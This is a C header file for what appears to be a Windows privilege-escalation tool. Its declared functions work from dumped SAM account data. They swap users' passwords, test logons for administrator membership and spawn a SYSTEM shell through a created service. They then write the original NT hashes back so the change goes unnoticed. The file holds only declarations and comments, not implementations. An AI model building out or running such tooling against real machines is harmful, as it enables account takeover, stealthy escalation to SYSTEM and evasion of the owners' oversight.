#pragma once
#include "common.h"
#include "sam.h"

// Change a local user's password using SamrChangePasswordUser / NetUserSetInfo.
// wszUsername — target account name
// wszNewPass  — new password to set
BOOL ChangeUserPassword(const WCHAR* wszUsername, const WCHAR* wszNewPass);

// Restore a user's original NT hash after escalation.
// Uses SamrSetInformationUser to write the hash directly.
BOOL RestoreNTHash(const WCHAR* wszUsername, const BYTE bOrigHash[16]);

// Log on as the specified user and check if they're in BUILTIN\Administrators.
// wszUsername, wszPassword — credentials to test
// phToken — receives the logon token on success (caller must CloseHandle)
BOOL LogonAndCheckAdmin(
    const WCHAR* wszUsername,
    const WCHAR* wszPassword,
    PHANDLE phToken
);

// Create a Windows service that runs as SYSTEM and launches conhost.exe
// in the caller's session for interactive access.
// hToken — admin token from LogonAndCheckAdmin
BOOL SpawnSystemShell(HANDLE hToken);

// Main escalation orchestrator.
// Iterates all dumped users, skips service accounts, attempts escalation.
// wszTempPassword — temporary password used during the swap
BOOL EscalateAll(PSAM_DUMP_RESULT pDump, const WCHAR* wszTempPassword);
